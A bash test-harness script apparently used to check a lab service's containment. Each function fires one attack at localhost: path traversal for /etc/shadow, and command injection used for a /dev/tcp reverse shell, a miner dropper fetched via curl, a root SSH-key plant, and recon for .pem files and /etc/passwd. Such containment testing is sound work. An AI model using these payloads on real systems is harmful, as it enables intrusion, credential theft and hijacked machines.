#!/usr/bin/env bash
# Real attacks against the lab service, launched from outside its cgroup (the
# attacker's side). Sourced by run.sh; each function fires one attack and returns.
# Whatever the attacker gets back is kept in $OUT/loot-*.txt, so containment can be
# judged by what actually leaked, not by what helix says it did.

URL=http://127.0.0.1:8080

# Command injection through /tools/wordcount: the service runs  echo '<text>' | wc -w
# $1 = injected text, $2 = loot file name
inject() {
  curl -s -m 8 -G "$URL/tools/wordcount" --data-urlencode "text=$1" -o "$OUT/loot-$2.txt" || true
}

# 1. Path traversal: the service itself reads /etc/shadow. No new process at all.
attack_traversal() {
  curl -s -m 8 -o "$OUT/loot-traversal.txt" "$URL/notes/..%2F..%2F..%2Fetc%2Fshadow" || true
}

# 2. Reverse shell to the attacker's listener, who then types a few commands.
# $1 = loot file name
attack_reverse_shell() {
  { sleep 3; printf 'id\nuname -a\ncat /etc/passwd\nls -la /root\nexit\n'; sleep 3; } \
    | timeout 25 nc -l 4444 > "$OUT/loot-${1:-reverse_shell}.txt" 2>&1 &
  sleep 0.5
  inject "x'; nohup bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' >/dev/null 2>&1 & echo '" "${1:-reverse_shell}-http"
}

# 3. Dropper: download a miner from the attacker's server and run it. Shares land in pool.log.
attack_miner() {
  inject "x'; curl -s http://127.0.0.1:8000/miner.py | nohup python3 - >/dev/null 2>&1 & echo '" miner
}

# 4. Persistence: plant an SSH key for root.
attack_persistence() {
  inject "x'; mkdir -p /root/.ssh; echo \"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHelixLabFakeKey attacker\" >> /root/.ssh/authorized_keys; echo '" persistence
}

# 5. Recon: hunt for keys and users; the output comes back in the HTTP response.
attack_recon() {
  inject "x'; find / -xdev -name \"*.pem\" 2>/dev/null | head -5; cat /etc/passwd; echo '" recon
}
